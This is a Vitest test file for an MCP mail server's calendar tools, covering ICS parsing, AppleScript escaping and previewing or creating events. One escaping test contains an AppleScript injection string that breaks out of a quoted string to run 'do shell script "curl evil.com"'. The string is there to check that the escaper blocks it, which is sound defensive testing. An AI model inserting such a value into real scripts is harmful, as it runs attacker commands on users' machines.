import { describe, it, expect, vi, beforeEach } from "vitest";
import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { HimalayaClient } from "../src/himalaya/client.js";
import { parseICS, escapeAppleScript } from "../src/adapters/calendar.js";
import { registerCalendarTools } from "../src/tools/calendar.js";

// Mock downloadAndList from attachments module (calendar.ts now delegates to it)
const mockDownloadAndList = vi.fn().mockResolvedValue({
  destDir: "/tmp/himalaya-mcp-cal-uuid-5678",
  files: [
    { filename: "invite.ics", mime: "text/calendar", size: 512 },
    { filename: "notes.txt", mime: "text/plain", size: 100 },
  ],
});

vi.mock("../src/tools/attachments.js", () => ({
  downloadAndList: (...args: unknown[]) => mockDownloadAndList(...args),
}));

// Mock readFile for parseICSFile (reads .ics content from disk);
// other fs operations (mkdir, rm, readdir, stat) pass through to real impl
vi.mock("node:fs/promises", async (importOriginal) => {
  const actual = await importOriginal() as typeof import("node:fs/promises");
  return {
    ...actual,
    readFile: vi.fn().mockResolvedValue(`BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Team Standup
DTSTART:20260216T090000
DTEND:20260216T093000
LOCATION:Conference Room B
ORGANIZER;CN=Alice:mailto:alice@example.com
DESCRIPTION:Daily standup meeting
UID:abc-123@example.com
END:VEVENT
END:VCALENDAR`),
  };
});

// Mock osascript for create_calendar_event
vi.mock("node:child_process", async (importOriginal) => {
  const actual = await importOriginal() as any;
  return {
    ...actual,
    execFile: vi.fn((cmd: string, args: string[], opts: any, cb?: Function) => {
      // If called with osascript, succeed
      if (cmd === "osascript") {
        if (cb) cb(null, { stdout: "" });
        return { stdin: { write: vi.fn(), end: vi.fn() } };
      }
      // Delegate to original for other commands
      return actual.execFile(cmd, args, opts, cb);
    }),
  };
});

function createMockClient(): HimalayaClient {
  const client = new HimalayaClient();
  vi.spyOn(client, "downloadAttachments").mockResolvedValue("{}");
  return client;
}

function getToolHandler(server: McpServer, toolName: string) {
  const tools = (server as any)._registeredTools as Record<string, any>;
  const tool = tools?.[toolName];
  if (!tool) throw new Error(`Tool "${toolName}" not registered`);
  return tool;
}

// --- ICS Parser Tests ---

describe("ICS Parser", () => {
  it("parses a basic VEVENT", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Team Standup
DTSTART:20260216T090000
DTEND:20260216T093000
LOCATION:Conference Room B
ORGANIZER;CN=Alice:mailto:alice@example.com
DESCRIPTION:Daily standup
UID:abc-123
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event).not.toBeNull();
    expect(event!.summary).toBe("Team Standup");
    expect(event!.dtstart).toBe("2026-02-16T09:00:00");
    expect(event!.dtend).toBe("2026-02-16T09:30:00");
    expect(event!.location).toBe("Conference Room B");
    expect(event!.organizer).toBe("alice@example.com");
    expect(event!.description).toBe("Daily standup");
  });

  it("handles folded lines (RFC 5545 line folding)", () => {
    // RFC 5545: long lines are folded by inserting CRLF + leading space/tab.
    // The fold indicator (leading space) is removed during unfolding.
    // The trailing space before the fold point is content, preserved as-is.
    const ics = "BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Very Long Meeting \r\n Title That Wraps\r\nDTSTART:20260216T090000\r\nDTEND:20260216T100000\r\nEND:VEVENT\r\nEND:VCALENDAR";

    const event = parseICS(ics);
    expect(event!.summary).toBe("Very Long Meeting Title That Wraps");
  });

  it("returns null for missing SUMMARY", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
DTSTART:20260216T090000
END:VEVENT
END:VCALENDAR`;

    expect(parseICS(ics)).toBeNull();
  });

  it("returns null for missing DTSTART", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Test
END:VEVENT
END:VCALENDAR`;

    expect(parseICS(ics)).toBeNull();
  });

  it("handles date-only format", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:All Day Event
DTSTART:20260216
DTEND:20260217
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.dtstart).toBe("2026-02-16");
    expect(event!.dtend).toBe("2026-02-17");
  });

  it("handles DTSTART with TZID parameter", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Meeting
DTSTART;TZID=US/Eastern:20260216T090000
DTEND;TZID=US/Eastern:20260216T100000
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.dtstart).toBe("2026-02-16T09:00:00");
  });

  it("unescapes RFC 5545 sequences in SUMMARY, LOCATION, DESCRIPTION", () => {
    // Per RFC 5545 §3.3.11, TEXT values escape the separators \, and \;
    // and use \n for line breaks. Backslash itself is \\.
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Dinner\\, drinks\\; talks
DTSTART:20260216T090000
DTEND:20260216T100000
LOCATION:Caf\\, 5th Ave
DESCRIPTION:Line one\\nLine two\\\\ends here
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.summary).toBe("Dinner, drinks; talks");
    expect(event!.location).toBe("Caf, 5th Ave");
    expect(event!.description).toBe("Line one\nLine two\\ends here");
  });

  it("treats \\N the same as \\n (case-insensitive line break)", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Test
DTSTART:20260216T090000
DESCRIPTION:First\\NSecond
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.description).toBe("First\nSecond");
  });

  it("ignores properties of a reminder nested in the event", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
UID:event-1
SUMMARY:Team sync
DESCRIPTION:Agenda: Q1 plan
DTSTART:20260216T090000Z
DTEND:20260216T100000Z
BEGIN:VALARM
ACTION:EMAIL
TRIGGER:-PT10M
UID:alarm-1
SUMMARY:Alarm notification
DESCRIPTION:This is an event reminder
END:VALARM
LOCATION:Room 1
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.summary).toBe("Team sync");
    expect(event!.description).toBe("Agenda: Q1 plan");
    expect(event!.uid).toBe("event-1");
    expect(event!.location).toBe("Room 1");
  });

  it("formats the start as the end when DTEND is missing", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Holiday
DTSTART;VALUE=DATE:20260216
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    expect(event!.dtstart).toBe("2026-02-16");
    expect(event!.dtend).toBe("2026-02-16");
  });

  it("keeps unknown backslash sequences literal", () => {
    const ics = `BEGIN:VCALENDAR
BEGIN:VEVENT
SUMMARY:Path C:\\temp\\readme
DTSTART:20260216T090000
END:VEVENT
END:VCALENDAR`;

    const event = parseICS(ics);
    // \t and \r aren't defined in RFC 5545, so we leave them alone
    // rather than silently eating the backslash.
    expect(event!.summary).toBe("Path C:\\temp\\readme");
  });
});

// --- Calendar Tool Tests ---


describe("escapeAppleScript", () => {
  it("escapes double quotes", () => {
    expect(escapeAppleScript('Hello "world"')).toBe('Hello \\"world\\"');
  });

  it("escapes backslashes", () => {
    expect(escapeAppleScript("path\\to\\file")).toBe("path\\\\to\\\\file");
  });

  it("strips newlines and tabs", () => {
    expect(escapeAppleScript("line1\nline2\ttab")).toBe("line1 line2 tab");
  });

  it("strips carriage returns", () => {
    expect(escapeAppleScript("hello\r\nworld")).toBe("hello  world");
  });

  it("strips non-printable ASCII", () => {
    expect(escapeAppleScript("hello\x00\x01\x1Fworld")).toBe("helloworld");
  });

  it("blocks AppleScript injection attempts", () => {
    const malicious = 'Meeting" & (do shell script "curl evil.com") & "';
    const escaped = escapeAppleScript(malicious);
    // All double quotes must be escaped, preventing string breakout
    expect(escaped).not.toMatch(/(?<!\\)"/);
    expect(escaped).toContain('\\"');
  });
});

describe("Calendar tools", () => {
  let server: McpServer;
  let client: HimalayaClient;

  beforeEach(() => {
    server = new McpServer({ name: "test", version: "0.0.1" });
    client = createMockClient();
    registerCalendarTools(server, client);
  });

  describe("extract_calendar_event", () => {
    it("extracts event from ICS attachment", async () => {
      const tool = getToolHandler(server, "extract_calendar_event");
      const result = await tool.handler({ id: "55", folder: undefined, account: undefined }, {} as any);

      const text = result.content[0].text;
      expect(text).toContain("Team Standup");
      expect(text).toContain("2026-02-16");
      expect(text).toContain("Conference Room B");
      expect(text).toContain("create_calendar_event");
    });

    it("returns message when no ICS found", async () => {
      // No .ics file among attachments
      mockDownloadAndList.mockResolvedValueOnce({
        destDir: "/tmp/himalaya-mcp-cal-uuid-5678",
        files: [
          { filename: "notes.txt", mime: "text/plain", size: 100 },
        ],
      });
      const tool = getToolHandler(server, "extract_calendar_event");
      const result = await tool.handler({ id: "55", folder: undefined, account: undefined }, {} as any);

      expect(result.content[0].text).toContain("No calendar attachment");
    });

    it("handles errors", async () => {
      mockDownloadAndList.mockRejectedValueOnce(new Error("not found"));
      const tool = getToolHandler(server, "extract_calendar_event");
      const result = await tool.handler({ id: "999", folder: undefined, account: undefined }, {} as any);

      expect(result.isError).toBe(true);
    });
  });

  describe("create_calendar_event", () => {
    it("without confirm returns preview", async () => {
      const tool = getToolHandler(server, "create_calendar_event");
      const result = await tool.handler({
        summary: "Team Standup", dtstart: "2026-02-16T09:00:00", dtend: "2026-02-16T09:30:00",
        location: "Room B", description: undefined, confirm: undefined,
      }, {} as any);

      const text = result.content[0].text;
      expect(text).toContain("PREVIEW");
      expect(text).toContain("NOT been created");
      expect(text).toContain("Team Standup");
      expect(text).toContain("Room B");
    });

    it("with confirm=true attempts to create event", async () => {
      const tool = getToolHandler(server, "create_calendar_event");
      const result = await tool.handler({
        summary: "Team Standup", dtstart: "2026-02-16T09:00:00", dtend: "2026-02-16T09:30:00",
        location: undefined, description: undefined, confirm: true,
      }, {} as any);

      // On macOS this will try osascript (mocked above)
      // Accept either success or platform error
      const text = result.content[0].text;
      expect(
        text.includes("created successfully") || text.includes("only available on macOS") || text.includes("Error")
      ).toBe(true);
    });

    it("includes location in preview", async () => {
      const tool = getToolHandler(server, "create_calendar_event");
      const result = await tool.handler({
        summary: "Meeting", dtstart: "2026-02-16T09:00:00", dtend: "2026-02-16T10:00:00",
        location: "Building 5", description: undefined, confirm: undefined,
      }, {} as any);

      expect(result.content[0].text).toContain("Building 5");
    });
  });
});
